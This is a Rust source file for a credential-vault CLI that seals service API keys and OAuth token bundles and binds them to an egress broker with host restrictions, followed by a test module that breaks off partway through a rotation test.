// Copyright 2026 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! Service-scoped credential CLI path (Extras milestone EX1; OAuth2 bundles and
//! the broker hand-off are Department SaaS Connectors M2).
//!
//! `ah credentials add/import/list/remove` accept **named service secrets** —
//! credentials beyond the agent logins (the Figma PAT/OAuth is the first,
//! Extras §"Credential Integration") — keyed by `(name, service)`. Each secret
//! is sealed as a personal vault object with its own per-secret DEK under the
//! existing RUK → UMK → identity → DEK envelope (**no new crypto**), so it
//! syncs, shares (single-DEK re-wrap), and rotates like any credential.
//!
//! The agent-login path in [`super::commands`] is unchanged; these helpers are
//! only reached when the caller passes `--service`.
//!
//! # OAuth2 bundles (M2)
//!
//! For the seven OAuth connectors ([`super::service_oauth::PROFILES`]) a
//! `--kind oauth_subscription` credential is an
//! [`OAuthBundle`](super::service_oauth::OAuthBundle): the access token is the
//! payload's `secret` (what a reader that knows only service credentials sees,
//! the least powerful token) and everything else — **the refresh token**, the
//! expiry, the OAuth client, the exact egress hosts — is the sibling `oauth`
//! object. [`broker_bridge`] hands that to `ah-credential-broker`, the only
//! place the refresh token is ever used; the sandbox is given the placeholder
//! `ah_broker_ref:<svc>:<cred>`.
#![allow(clippy::disallowed_methods)] // CLI is allowed to print to stdout/stderr

use std::path::PathBuf;
use std::time::Duration;

use ah_credentials::CredentialsConfig;
use ah_domain_types::egress_host::validate_egress_host;
use ah_vault::{ServiceCredentialKind, Vault};
use anyhow::{Result, anyhow, bail};
use clap::ValueEnum;
use serde_json::{Value, json};

use super::service_oauth::{
    AcquireParams, Endpoints, OAuthAcquireArgs, OAuthBundle, OAuthFlow, OperatorEnv, PromptPlan,
    acquire_device_code, acquire_pkce, bundle_from_secret_text, is_valid_ref_component,
    operator_prompt_refusal, plan_operator_prompt, profile_for, shell_quote,
};
use crate::login::browser_flow::{BrowserOpener, SystemBrowserOpener};

/// The registered service-credential kinds, as a CLI `--kind` value. Mirrors
/// [`ah_vault::ServiceCredentialKind`] / the `AuthMode` classes. The vault and every
/// document spell them `bearer_token` / `oauth_subscription` / `api_key`, which
/// are accepted as aliases of clap's own kebab-case spellings (`bearer-token`,
/// …): before the aliases existed, every documented `--kind api_key` example
/// was answered with "invalid value".
#[derive(Debug, Clone, Copy, PartialEq, Eq, ValueEnum)]
pub enum ServiceKindArg {
    /// Opaque provider-native bearer token (`bearer_token`); a Figma PAT.
    #[value(alias = "bearer_token")]
    BearerToken,
    /// OAuth / subscription token credential (`oauth_subscription`).
    #[value(alias = "oauth_subscription")]
    OauthSubscription,
    /// Standard API-key credential (`api_key`).
    #[value(alias = "api_key")]
    ApiKey,
}

impl From<ServiceKindArg> for ServiceCredentialKind {
    fn from(k: ServiceKindArg) -> Self {
        match k {
            ServiceKindArg::BearerToken => ServiceCredentialKind::BearerToken,
            ServiceKindArg::OauthSubscription => ServiceCredentialKind::OauthSubscription,
            ServiceKindArg::ApiKey => ServiceCredentialKind::ApiKey,
        }
    }
}

/// A resolved service-credential to seal into the vault.
pub struct ServiceCredentialInput {
    /// The credential name (e.g. `figma-pat`).
    pub name: String,
    /// The service the credential is for (e.g. `figma`).
    pub service: String,
    /// The registered credential kind.
    pub kind: ServiceCredentialKind,
    /// The secret material (a text token). For an OAuth bundle this is the
    /// access token.
    pub secret: String,
    /// The OAuth2 bundle, for the OAuth connector services.
    pub oauth: Option<OAuthBundle>,
    /// The exact hosts a static (`api_key` / `bearer_token`) secret may be
    /// released to by the broker. An OAuth bundle carries its own list.
    pub allowed_egress_hosts: Vec<String>,
}

impl Drop for ServiceCredentialInput {
    fn drop(&mut self) {
        use zeroize::Zeroize as _;
        self.secret.zeroize();
    }
}

impl ServiceCredentialInput {
    /// A plain input, as the EX1 path builds it.
    pub fn new(name: String, service: String, kind: ServiceCredentialKind, secret: String) -> Self {
        Self {
            name,
            service,
            kind,
            secret,
            oauth: None,
            allowed_egress_hosts: Vec::new(),
        }
    }

    /// Settle the OAuth shape of an input before it is sealed.
    ///
    /// * An `oauth_subscription` credential of an OAuth connector service must
    ///   carry a bundle. One may be supplied as JSON in `secret` (an import of
    ///   a bundle obtained elsewhere); a bare token is refused, because a
    ///   connector token with no refresh token, client or host list cannot be
    ///   refreshed or brokered.
    /// * A bundle on any other kind or service is refused.
    /// * Every egress host obeys the manifest's exact-host rule.
    fn normalized(mut self) -> Result<Self> {
        let oauth_connector = self.kind == ServiceCredentialKind::OauthSubscription
            && profile_for(&self.service).is_some();
        if oauth_connector && self.oauth.is_none() {
            let bundle = bundle_from_secret_text(&self.secret).map_err(|e| {
                anyhow!(
                    "{} is an OAuth connector: its oauth_subscription credential is a token \
                     bundle. Run `ah credentials add --service {} --credential {} --kind \
                     oauth_subscription --client-id <ID>` to sign in, or import a bundle as \
                     JSON ({e})",
                    self.service,
                    self.service,
                    self.name
                )
            })?;
            use zeroize::Zeroize as _;
            self.secret.zeroize();
            self.secret = bundle.access_token.clone();
            self.oauth = Some(bundle);
        }
        if self.oauth.is_some() && !oauth_connector {
            bail!(
                "an OAuth bundle can be sealed only for an OAuth connector service \
                 (quickbooks, xero, hubspot, salesforce, google-workspace, google-analytics, \
                 docusign) with --kind oauth_subscription"
            );
        }
        if let Some(bundle) = &self.oauth {
            bundle.validate()?;
            if !self.allowed_egress_hosts.is_empty() {
                bail!("--egress-host is carried inside the OAuth bundle; pass it when signing in");
            }
        }
        for host in &self.allowed_egress_hosts {
            validate_egress_host(host)
                .map_err(|reason| anyhow!("--egress-host {host:?} {reason}"))?;
        }
        Ok(self)
    }

    /// Serialize to the self-describing JSON payload sealed into the vault. The
    /// round-trip is byte-preserving; the launch-time injector reads `secret`
    /// back out and never writes it to the repo.
    fn to_payload(&self) -> Result<Vec<u8>> {
        let mut value = json!({
            "name": self.name,
            "service": self.service,
            "kind": self.kind.as_str(),
            "secret": self.secret,
        });
        if let Some(bundle) = &self.oauth {
            value["oauth"] = bundle.to_payload_object();
        } else if !self.allowed_egress_hosts.is_empty() {
            value["allowed_egress_hosts"] = json!(self.allowed_egress_hosts);
        }
        Ok(serde_json::to_vec(&value)?)
    }

    /// What the command reports about the sealed credential: never a token.
    fn report(&self) -> Value {
        match &self.oauth {
            Some(bundle) => json!({
                "allowed_egress_hosts": bundle.allowed_egress_hosts,
                "expires_at": bundle.expires_at,
                "refresh_token_stored": bundle.refresh_token.is_some(),
                "realm_id": bundle.realm_id,
                "scopes": bundle.scopes,
            }),
            None => json!({ "allowed_egress_hosts": self.allowed_egress_hosts }),
        }
    }
}

/// Open the local vault and unlock it, erroring when no vault is enrolled. The
/// service-credential seal needs the live UMK to wrap the fresh per-secret DEK.
pub(crate) fn open_unlocked_vault(
    config: &CredentialsConfig,
    vault_passphrase: Option<String>,
) -> Result<Vault> {
    let credentials_dir = config
        .storage_dir()
        .map_err(|e| anyhow!("resolve credentials storage dir: {e}"))?;
    let mut vault = Vault::open(&credentials_dir);
    if !vault.is_initialized() {
        bail!(
            "no vault on this device (run `ah login` first); service credentials require an enrolled vault"
        );
    }
    super::vault_unlock::unlock_vault(&mut vault, vault_passphrase)?;
    Ok(vault)
}

/// Open the local vault without unlocking (list/remove operate on opaque
/// ciphertext metadata, so no UMK is needed).
fn open_vault(config: &CredentialsConfig) -> Result<Vault> {
    let credentials_dir = config
        .storage_dir()
        .map_err(|e| anyhow!("resolve credentials storage dir: {e}"))?;
    let vault = Vault::open(&credentials_dir);
    if !vault.is_initialized() {
        bail!(
            "no vault on this device (run `ah login` first); service credentials require an enrolled vault"
        );
    }
    Ok(vault)
}

/// Seal `input` into an unlocked vault and print the result. Shared by the
/// plain path and the OAuth acquisition.
fn seal_and_report(
    vault: &mut Vault,
    existed: bool,
    input: &ServiceCredentialInput,
    json_output: bool,
    action: &str,
) -> Result<()> {
    // The serialized payload carries every secret in the bundle: wipe it once sealed.
    let payload = zeroize::Zeroizing::new(input.to_payload()?);
    let id = vault.seal_service_credential(&input.name, &input.service, &payload)?;
    let hosts_note = input
        .oauth
        .as_ref()
        .map(|b| b.allowed_egress_hosts.clone())
        .unwrap_or_else(|| input.allowed_egress_hosts.clone());

    if json_output {
        let mut value = json!({
            "action": if existed { "rotated" } else { action },
            "name": input.name,
            "service": input.service,
            "kind": input.kind.as_str(),
            "object_id": id,
        });
        if input.oauth.is_some() || !input.allowed_egress_hosts.is_empty() {
            value["credential"] = input.report();
        }
        println!("{}", serde_json::to_string_pretty(&value)?);
    } else {
        let verb = if existed { "Rotated" } else { "Sealed" };
        println!(
            "{verb} service credential '{}' for service '{}' ({}) into the vault [{}].",
            input.name,
            input.service,
            input.kind.as_str(),
            id
        );
        if !hosts_note.is_empty() {
            println!(
                "The broker will release it only to: {}.",
                hosts_note.join(", ")
            );
        }
        if let Some(bundle) = &input.oauth {
            if bundle.refresh_token.is_none() {
                println!(
                    "Note: the provider issued no refresh token, so the broker cannot renew \
                     this credential; sign in again when the access token expires."
                );
            }
        }
    }
    Ok(())
}

/// `ah credentials add --service … --credential … --kind …` (and the `import`
/// path, which resolves the secret from a file/env first): seal a named service
/// credential into the vault, rotating in place if one already exists.
pub fn add_service_credential(
    config: &CredentialsConfig,
    input: ServiceCredentialInput,
    vault_passphrase: Option<String>,
    json_output: bool,
    action: &str,
) -> Result<()> {
    let input = input.normalized()?;
    let existed = {
        let vault = open_vault(config)?;
        vault
            .service_credential_ids()?
            .contains(&ah_vault::svc_object_id(&input.name, &input.service))
    };
    let mut vault = open_unlocked_vault(config, vault_passphrase)?;
    seal_and_report(&mut vault, existed, &input, json_output, action)
}

/// What `ah credentials add --service <oauth connector> --kind
/// oauth_subscription` was asked to do, before a flow runs.
pub struct OAuthRequest {
    /// The connector service.
    pub service: String,
    /// The credential name.
    pub credential: String,
    /// The acquisition options.
    pub args: OAuthAcquireArgs,
}

/// Whether a `--service` invocation is an OAuth sign-in (rather than the
/// sealing of a token the caller already holds): an OAuth connector, the
/// `oauth_subscription` kind, and no secret supplied by flag, file or
/// environment.
pub fn is_oauth_sign_in(
    service: &str,
    kind: Option<ServiceKindArg>,
    secret: &Option<String>,
    secret_file: &Option<PathBuf>,
) -> bool {
    profile_for(service).is_some()
        && kind == Some(ServiceKindArg::OauthSubscription)
        && secret.is_none()
        && secret_file.is_none()
        && ah_proc_contain::server_secrets::var("AH_SERVICE_SECRET").map_or(true, |v| v.is_empty())
}

/// The command line the operator would run, for the "run this in a split"
/// advice. Every word is shell-quoted ([`shell_quote`]) because the flag values
/// came from whoever started the command, which may be an agent the operator
/// does not control. It carries flags only, never a secret: a client secret is
/// read from `AH_OAUTH_CLIENT_SECRET`, which the refusal names separately
/// ([`operator_split_note`]) instead of repeating.
fn operator_command_line(request: &OAuthRequest) -> String {
    let mut words: Vec<String> = [
        "ah",
        "credentials",
        "add",
        "--service",
        &request.service,
        "--credential",
        &request.credential,
        "--kind",
        "oauth_subscription",
    ]
    .iter()
    .map(|word| shell_quote(word))
    .collect();
    let mut flag = |name: &str, value: &str| {
        words.push(name.to_string());
        words.push(shell_quote(value));
    };
    if let Some(id) = &request.args.client_id {
        flag("--client-id", id);
    }
    for host in &request.args.egress_hosts {
        flag("--egress-host", host);
    }
    for scope in &request.args.scopes {
        flag("--scope", scope);
    }
    if let Some(port) = request.args.redirect_port {
        flag("--redirect-port", &port.to_string());
    }
    if let Some(oauth_flow) = request.args.oauth_flow {
        let name = oauth_flow
            .to_possible_value()
            .map(|v| v.get_name().to_string())
            .unwrap_or_default();
        flag("--oauth-flow", &name);
    }
    words.join(" ")
}

/// What the operator must add to the split for a confidential client: the
/// secret is not in the command line, and the new pane does not inherit the
/// agent's environment.
fn operator_split_note(request: &OAuthRequest) -> &'static str {
    if request.args.client_secret.is_some() {
        " This application is confidential: export AH_OAUTH_CLIENT_SECRET in that pane first."
    } else {
        ""
    }
}

/// `ah credentials add --service <oauth connector> --kind oauth_subscription`:
/// sign in at the provider and seal the resulting token bundle.
pub async fn acquire_oauth_service_credential(
    config: &CredentialsConfig,
    request: OAuthRequest,
    vault_passphrase: Option<String>,
    json_output: bool,
    action: &str,
) -> Result<()> {
    let profile = profile_for(&request.service)
        .ok_or_else(|| anyhow!("{} is not an OAuth connector service", request.service))?;
    let env = OperatorEnv::from_process();
    acquire_oauth_service_credential_with(
        config,
        &request,
        Endpoints::of(profile),
        &env,
        &SystemBrowserOpener,
        &mut std::io::stderr(),
        super::service_oauth::DEVICE_MAX_WAIT,
        vault_passphrase,
        json_output,
        action,
    )
    .await
}

/// [`acquire_oauth_service_credential`] with its environment injected: the
/// endpoints, the operator's terminal facts, the browser opener, the prompt
/// writer and the device wait. This is what the tests drive, against local
/// mock issuers.
#[allow(clippy::too_many_arguments)]
pub async fn acquire_oauth_service_credential_with(
    config: &CredentialsConfig,
    request: &OAuthRequest,
    endpoints: Endpoints,
    env: &OperatorEnv,
    opener: &dyn BrowserOpener,
    prompt: &mut impl std::io::Write,
    device_max_wait: Duration,
    vault_passphrase: Option<String>,
    json_output: bool,
    action: &str,
) -> Result<()> {
    let profile = profile_for(&request.service)
        .ok_or_else(|| anyhow!("{} is not an OAuth connector service", request.service))?;
    // Fail on the cheap, local problems before a human is sent to a browser.
    if !is_valid_ref_component(&request.credential) || !is_valid_ref_component(&request.service) {
        bail!(
            "the credential name {:?} cannot be used in a broker placeholder: use 1 to 64 letters, \
             digits, '_' or '-'",
            request.credential
        );
    }
    let client_id = request.args.client_id.clone().filter(|id| !id.trim().is_empty()).ok_or_else(
        || {
            anyhow!(
                "--client-id <ID> is required: register an OAuth application with {} and pass its \
             client id (see {})",
                request.service,
                profile.docs
            )
        },
    )?;
    let params = AcquireParams {
        client_id,
        client_secret: request.args.client_secret.clone().filter(|s| !s.is_empty()),
        scopes: request.args.scopes.clone(),
        extra_egress_hosts: super::service_oauth::collect_egress_hosts(&request.args.egress_hosts)?,
        redirect_port: request.args.redirect_port,
    };
    let plan = plan_operator_prompt(env, request.args.oauth_flow);
    if let Some(refusal) = operator_prompt_refusal(&plan, &operator_command_line(request)) {
        let mut refusal = refusal;
        refusal.advice.push_str(operator_split_note(request));
        return Err(anyhow::Error::new(refusal));
    }
    let PromptPlan::Inline { flow, open_browser } = plan else {
        unreachable!("a plan without a refusal is inline");
    };
    // Open and unlock the vault BEFORE the sign-in, so a wrong passphrase costs
    // the operator a retry rather than a completed grant.
    let existed = open_vault(config)?.service_credential_ids()?.contains(&ah_vault::svc_object_id(
        &request.credential,
        &request.service,
    ));
    let mut vault = open_unlocked_vault(config, vault_passphrase)?;

    let bundle = match flow {
        OAuthFlow::Pkce => {
            let opener: Option<&dyn BrowserOpener> = open_browser.then_some(opener);
            acquire_pkce(profile, &endpoints, &params, prompt, opener).await?
        }
        OAuthFlow::DeviceCode => {
            acquire_device_code(profile, &endpoints, &params, prompt, device_max_wait).await?
        }
    };
    let mut input = ServiceCredentialInput::new(
        request.credential.clone(),
        request.service.clone(),
        ServiceCredentialKind::OauthSubscription,
        bundle.access_token.clone(),
    );
    input.oauth = Some(bundle);
    let input = input.normalized()?;
    seal_and_report(&mut vault, existed, &input, json_output, action)
}

/// `ah credentials list --services`: list the sealed service-credential object
/// ids present in the vault.
pub fn list_service_credentials(config: &CredentialsConfig, json_output: bool) -> Result<()> {
    let credentials_dir = config
        .storage_dir()
        .map_err(|e| anyhow!("resolve credentials storage dir: {e}"))?;
    let vault = Vault::open(&credentials_dir);
    let ids = if vault.is_initialized() {
        vault.service_credential_ids()?
    } else {
        Vec::new()
    };

    if json_output {
        println!(
            "{}",
            serde_json::to_string_pretty(&json!({ "service_credentials": ids }))?
        );
    } else if ids.is_empty() {
        println!("No service credentials in the vault.");
    } else {
        println!("Service credentials ({}):", ids.len());
        for id in &ids {
            println!("  {id}");
        }
    }
    Ok(())
}

/// `ah credentials remove --service … <name>`: delete a sealed service
/// credential from the vault.
pub fn remove_service_credential(
    config: &CredentialsConfig,
    name: &str,
    service: &str,
    json_output: bool,
) -> Result<()> {
    let mut vault = open_vault(config)?;
    let removed = vault.remove_service_credential(name, service)?;
    if !removed {
        bail!("no service credential '{name}' for service '{service}' in the vault");
    }
    if json_output {
        println!(
            "{}",
            serde_json::to_string_pretty(&json!({
                "removed": name,
                "service": service,
            }))?
        );
    } else {
        println!("Removed service credential '{name}' for service '{service}'.");
    }
    Ok(())
}

/// The hand-off from the sealed credentials to `ah-credential-broker`.
///
/// Unix only, like the broker: the broker process is the one place a connector
/// secret is read back out of the vault and used.
///
/// It stays in `ah-cli` rather than a library of its own because the session's
/// egress broker is not an executable of its own: operator decision F chose
/// the launcher broker (F3), `llm_api_proxy::connector_broker`, which runs
/// inside the `ah agent start` process, and that process is `ah-cli`, which
/// already links both `llm-api-proxy` and the OAuth refresh client
/// ([`super::service_oauth`]) this bridge uses. A split would be needed only
/// if the broker became a separate executable (as the out-of-uid broker of
/// milestone M8 will be).
#[cfg(unix)]
pub mod broker_bridge {
    use std::cell::RefCell;

    use anyhow::Context as _;

    use ah_credential_broker::destination::ConnectorEgressPolicy;
    use ah_credential_broker::relay::{
        ClientAuthStyle, ConnectorRelay, OAuthTokenService, OAuthTokenSet, PersistError,
        PersistRequest, RefreshRequest, RefreshedTokens, TokenRefreshError,
    };
    use ah_domain_types::egress_host::{SealedCredentialShape, credential_release_hosts};
    use zeroize::Zeroizing;

    use super::*;
    use crate::credentials::service_oauth::{
        ClientAuth, TokenRequestFailure, refresh_access_token, url_host,
    };

    /// One credential the broker should serve.
    #[derive(Clone, Debug, PartialEq, Eq)]
    pub struct ConnectorBindingSpec {
        /// The connector Extension that declares the credential, named in
        /// every refusal to bind it (`stripe-finance`).
        pub connector: String,
        /// The vault service the credential is sealed under and its
        /// placeholder names (`quickbooks`): the connector manifest's declared
        /// `[[credentials]] service` (operator decision H).
        pub service: String,
        /// The credential name (`qbo-oauth`).
        pub credential: String,
        /// The hosts the connector manifest declares
        /// (`[connector_policy] allowed_egress_hosts`). The broker releases the
        /// credential only to the hosts in **both** this list and the list
        /// sealed with the credential, so neither a manifest nor a stale
        /// credential can widen where it goes. `None` for an OAuth bundle uses
        /// the sealed list alone; a static credential then must carry its own.
        pub manifest_hosts: Option<Vec<String>>,
    }

    /// Run a future to completion on a fresh single-threaded runtime on its own
    /// thread, so the sync broker trait can be called from inside or outside
    /// a tokio runtime.
    fn block_on<F>(future: F) -> F::Output
    where
        F: std::future::Future + Send,
        F::Output: Send,
    {
        std::thread::scope(|scope| {
            scope
                .spawn(|| {
                    tokio::runtime::Builder::new_current_thread()
                        .enable_all()
                        .build()
                        .expect("build the refresh runtime")
                        .block_on(future)
                })
                .join()
                .expect("the refresh thread does not panic")
        })
    }

    /// The broker's [`OAuthTokenService`]: refreshes over HTTP and seals the new
    /// token set back into the vault.
    pub struct VaultTokenService {
        vault: RefCell<Vault>,
    }

    impl OAuthTokenService for VaultTokenService {
        fn refresh(
            &self,
            request: &RefreshRequest<'_>,
        ) -> Result<RefreshedTokens, TokenRefreshError> {
            let auth = match request.client_auth {
                ClientAuthStyle::Body => ClientAuth::Body,
                ClientAuthStyle::Basic => ClientAuth::Basic,
            };
            let answer = block_on(refresh_access_token(
                request.token_url,
                request.client_id,
                request.client_secret,
                auth,
                request.refresh_token,
            ))
            .map_err(|failure| match failure {
                TokenRequestFailure::Rejected => TokenRefreshError::Rejected,
                TokenRequestFailure::Malformed => TokenRefreshError::Malformed,
                _ => TokenRefreshError::Transport,
            })?;
            Ok(RefreshedTokens {
                access_token: Zeroizing::new(answer.access_token.clone()),
                refresh_token: answer.refresh_token.clone().map(Zeroizing::new),
                expires_in_secs: answer.expires_in,
            })
        }

        fn persist(&self, request: &PersistRequest<'_>) -> Result<(), PersistError> {
            let (service, credential) =
                (request.reference.service(), request.reference.credential());
            let mut vault = self.vault.borrow_mut();
            let current =
                vault.open_service_credential(credential, service).map_err(|_| PersistError)?;
            let mut payload: Value = serde_json::from_slice(&current).map_err(|_| PersistError)?;
            payload["secret"] = json!(request.access_token);
            let oauth =
                payload.get_mut("oauth").and_then(Value::as_object_mut).ok_or(PersistError)?;
            if let Some(refresh) = request.refresh_token {
                oauth.insert("refresh_token".to_string(), json!(refresh));
            }
            oauth.insert("expires_at".to_string(), json!(request.expires_at));
            let bytes = Zeroizing::new(serde_json::to_vec(&payload).map_err(|_| PersistError)?);
            vault
                .seal_service_credential(credential, service, &bytes)
                .map(|_| ())
                .map_err(|_| PersistError)
        }
    }

    /// The bindings a session's connectors need: one per `[[credentials]]`
    /// entry of every `saas-connector` among `extensions` (an Extension with
    /// `[connector_policy]`), keyed on the vault service the entry declares
    /// (operator decision H), with the connector manifest's
    /// `allowed_egress_hosts` as the list the sealed hosts are intersected
    /// with. The service is the `<svc>` of the placeholder the session is
    /// given, `ah_broker_ref:<service>:<name>`, so the binding the broker
    /// looks up for a placeholder is the vault entry sealed under that
    /// service; the Extension's own name keys nothing.
    ///
    /// Extensions without `[connector_policy]` are skipped: their credentials
    /// are not brokered. A connector credential without a declared service
    /// (which manifest validation refuses) and one `(service, name)` declared
    /// by two connectors (the relay binds a placeholder once, and neither
    /// manifest's host list may widen or narrow the other's) are refused.
    pub fn connector_binding_specs<'a>(
        extensions: impl IntoIterator<Item = &'a ah_extensions::schema::ExtensionManifest>,
    ) -> Result<Vec<ConnectorBindingSpec>> {
        let mut specs: Vec<ConnectorBindingSpec> = Vec::new();
        for manifest in extensions {
            let Some(policy) = &manifest.connector_policy else {
                continue;
            };
            for credential in &manifest.credentials {
                let service = credential.service.clone().ok_or_else(|| {
                    anyhow!(
                        "connector {} declares credential {} without the vault service it is \
                         sealed under",
                        manifest.name,
                        credential.name
                    )
                })?;
                if specs
                    .iter()
                    .any(|spec| spec.service == service && spec.credential == credential.name)
                {
                    bail!(
                        "{service}:{} is declared by more than one connector of this session; \
                         a placeholder is bound once",
                        credential.name
                    );
                }
                specs.push(ConnectorBindingSpec {
                    connector: manifest.name.clone(),
                    service,
                    credential: credential.name.clone(),
                    manifest_hosts: Some(policy.allowed_egress_hosts.clone()),
                });
            }
        }
        Ok(specs)
    }

    /// [`load_connector_relay`] for the connectors among `extensions`
    /// ([`connector_binding_specs`]): what the session's egress broker
    /// (`llm_api_proxy::connector_broker::ConnectorEgressBroker::bind`) is
    /// given. The broker moves the relay and the token service onto its one
    /// relay-owner thread, which serialises every substitution, so a rotated
    /// refresh token is used once and re-sealed into this vault.
    pub fn load_connector_bindings<'a>(
        vault: Vault,
        extensions: impl IntoIterator<Item = &'a ah_extensions::schema::ExtensionManifest>,
    ) -> Result<(ConnectorRelay, VaultTokenService)> {
        let specs = connector_binding_specs(extensions)?;
        load_connector_relay(vault, &specs)
    }

    /// Load `specs` out of an **unlocked** vault into a broker relay and the
    /// token service that refreshes and re-seals them.
    ///
    /// Every host list is re-validated by the broker; a credential whose sealed
    /// list and manifest list share no host is refused here, not at first use.
    pub fn load_connector_relay(
        mut vault: Vault,
        specs: &[ConnectorBindingSpec],
    ) -> Result<(ConnectorRelay, VaultTokenService)> {
        let mut relay = ConnectorRelay::new();
        for spec in specs {
            bind_one(&mut vault, &mut relay, spec).with_context(|| {
                format!(
                    "connector '{}' credential '{}' (vault service '{}') cannot be bound to the \
                     egress broker",
                    spec.connector, spec.credential, spec.service
                )
            })?;
        }
        Ok((
            relay,
            VaultTokenService {
                vault: RefCell::new(vault),
            },
        ))
    }

    /// Load one `spec` into `relay` ([`load_connector_relay`]).
    fn bind_one(
        vault: &mut Vault,
        relay: &mut ConnectorRelay,
        spec: &ConnectorBindingSpec,
    ) -> Result<()> {
        let sealed_ids = vault
            .service_credential_ids()
            .map_err(|e| anyhow!("list the vault's service credentials: {e}"))?;
        if !sealed_ids.contains(&ah_vault::svc_object_id(&spec.credential, &spec.service)) {
            bail!(
                "it is not sealed in the vault; run `ah credentials add --service {} \
                 --credential {}`",
                spec.service,
                spec.credential
            );
        }
        let sealed = vault
            .open_service_credential(&spec.credential, &spec.service)
            .map_err(|e| anyhow!("open {}:{}: {e}", spec.service, spec.credential))?;
        let payload: Value = serde_json::from_slice(&sealed).map_err(|_| {
            anyhow!(
                "{}:{} is not a service credential payload",
                spec.service,
                spec.credential
            )
        })?;
        // An `aws-provisioner` secret is read only by the process that mints
        // AWS sessions (AWC-AREQ2, Credential Threat Model control 15): the
        // broker never lends it, whatever a manifest declares.
        if payload
            .get("kind")
            .and_then(Value::as_str)
            .and_then(ServiceCredentialKind::parse)
            .is_some_and(|kind| !kind.is_injectable())
        {
            bail!(
                "{}:{} is an aws-provisioner credential: its secret only mints AWS sessions and \
                 is never lent to a connector",
                spec.service,
                spec.credential
            );
        }
        if payload.get("oauth").is_some() {
            let bundle = OAuthBundle::from_payload(&payload)?;
            let profile = profile_for(&spec.service)
                .ok_or_else(|| anyhow!("{} is not an OAuth connector service", spec.service))?;
            let token_hosts: Vec<String> = url_host(profile.token_url).into_iter().collect();
            // The one release rule the REST credential status reports too.
            let hosts = credential_release_hosts(
                SealedCredentialShape::OAuthBundle,
                &bundle.allowed_egress_hosts,
                spec.manifest_hosts.as_deref(),
            );
            let policy = ConnectorEgressPolicy::new(&spec.service, &hosts, &token_hosts)
                .map_err(|e| anyhow!("{e}"))?;
            let auth = match ClientAuth::parse(&bundle.client_auth) {
                Some(ClientAuth::Basic) => ClientAuthStyle::Basic,
                _ => ClientAuthStyle::Body,
            };
            let tokens = OAuthTokenSet::new(
                bundle.access_token.clone(),
                bundle.refresh_token.clone(),
                bundle.expires_at,
                bundle.client_id.clone(),
                bundle.client_secret.clone(),
                bundle.token_url.clone(),
                auth,
            );
            relay
                .register_oauth(&spec.credential, policy, tokens)
                .map_err(|e| anyhow!("{e}"))?;
        } else {
            let secret =
                payload.get("secret").and_then(Value::as_str).unwrap_or_default().to_string();
            let sealed_hosts: Vec<String> = payload
                .get("allowed_egress_hosts")
                .and_then(Value::as_array)
                .map(|hosts| hosts.iter().filter_map(Value::as_str).map(str::to_string).collect())
                .unwrap_or_default();
            if spec.manifest_hosts.is_none() && sealed_hosts.is_empty() {
                bail!(
                    "{}:{} carries no allowed egress hosts and no manifest list was given; \
                     refusing to bind a credential that could go anywhere",
                    spec.service,
                    spec.credential
                );
            }
            let hosts = credential_release_hosts(
                SealedCredentialShape::Static,
                &sealed_hosts,
                spec.manifest_hosts.as_deref(),
            );
            let policy = ConnectorEgressPolicy::new(&spec.service, &hosts, &[])
                .map_err(|e| anyhow!("{e}"))?;
            relay
                .register_static(&spec.credential, policy, secret)
                .map_err(|e| anyhow!("{e}"))?;
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    fn test_credentials_config(temp_dir: &tempfile::TempDir) -> CredentialsConfig {
        CredentialsConfig {
            storage_path: Some(temp_dir.path().to_path_buf()),
            default_accounts: HashMap::new(),
            auto_verify: Default::default(),
            usage_refresh: Default::default(),
            crypto: Default::default(),
            selection_strategy: Default::default(),
            proxy_auto_switch: false,
            selection: Default::default(),
            minting: Default::default(),
            passkey: Default::default(),
            base_config_dir: None,
            ah_home_override: None,
        }
    }

    /// The CLI service-credential path seals a figma-pat into the vault, lists +
    /// retrieves it byte-identically, rotates it, and removes it — exercising the
    /// add/list/remove plumbing against a real vault.
    /// The documented underscore spellings of `--kind` are accepted next to the
    /// kebab-case ones, and map to the vault's kinds.
    #[test]
    fn kind_accepts_the_documented_spellings() {
        for (spelling, expected) in [
            ("bearer_token", ServiceCredentialKind::BearerToken),
            ("bearer-token", ServiceCredentialKind::BearerToken),
            (
                "oauth_subscription",
                ServiceCredentialKind::OauthSubscription,
            ),
            (
                "oauth-subscription",
                ServiceCredentialKind::OauthSubscription,
            ),
            ("api_key", ServiceCredentialKind::ApiKey),
            ("api-key", ServiceCredentialKind::ApiKey),
        ] {
            let parsed = ServiceKindArg::from_str(spelling, false)
                .unwrap_or_else(|e| panic!("{spelling}: {e}"));
            assert_eq!(ServiceCredentialKind::from(parsed), expected, "{spelling}");
        }
        for bad in ["api key", "API_KEY", "oauth", ""] {
            assert!(ServiceKindArg::from_str(bad, false).is_err(), "{bad:?}");
        }
    }

    #[test]
    #[serial_test::parallel(env)]
    fn service_credential_cli_add_list_open_rotate_remove() {
        let temp_dir = tempfile::TempDir::new().expect("temp dir");
        let config = test_credentials_config(&temp_dir);
        let dir = config.storage_dir().expect("storage dir");

        // Enroll a vault so the service-credential path has somewhere to seal.
        {
            let mut v = Vault::open(&dir);
            v.create("svc-cli-passphrase").expect("create vault");
        }

        let input = ServiceCredentialInput::new(
            "figma-pat".to_string(),
            "figma".to_string(),
            ServiceKindArg::BearerToken.into(),
            "figd_CLI-figma-pat-secret-123".to_string(),
        );
        add_service_credential(
            &config,
            input,
            Some("svc-cli-passphrase".to_string()),
            true,
            "added",
        )
        .expect("add service credential");

        // The vault now lists the service credential id.
        let ids = {
            let v = Vault::open(&dir);
            v.service_credential_ids().expect("list ids")
        };
        assert_eq!(ids, vec![ah_vault::svc_object_id("figma-pat", "figma")]);

        // Retrieval yields the sealed JSON with the secret intact.
        {
            let mut v = Vault::open(&dir);
            v.unlock("svc-cli-passphrase").expect("unlock");
            let bytes = v.open_service_credential("figma-pat", "figma").expect("open");
            let value: serde_json::Value = serde_json::from_slice(&bytes).expect("json");
            assert_eq!(value["kind"], "bearer_token");
            assert_eq!(value["secret"], "figd_CLI-figma-pat-secret-123");
        }

        // Rotate: re-add with a fresh secret; retrieval reflects the new value.
        let rotated = ServiceCredentialInput::new(
            "figma-pat".to_string(),
            "figma".to_string(),
            ServiceKindArg::BearerToken.into(),
            "figd_CLI-figma-pat-ROTATED-456".to_string(),
        );
        add_service_credential(
            &config,
            rotated,
            Some("svc-cli-passphrase".to_string()),
            true,
            "added",
        )
        .expect("rotate service credential");
        {
            let mut v = Vault::open(&dir);
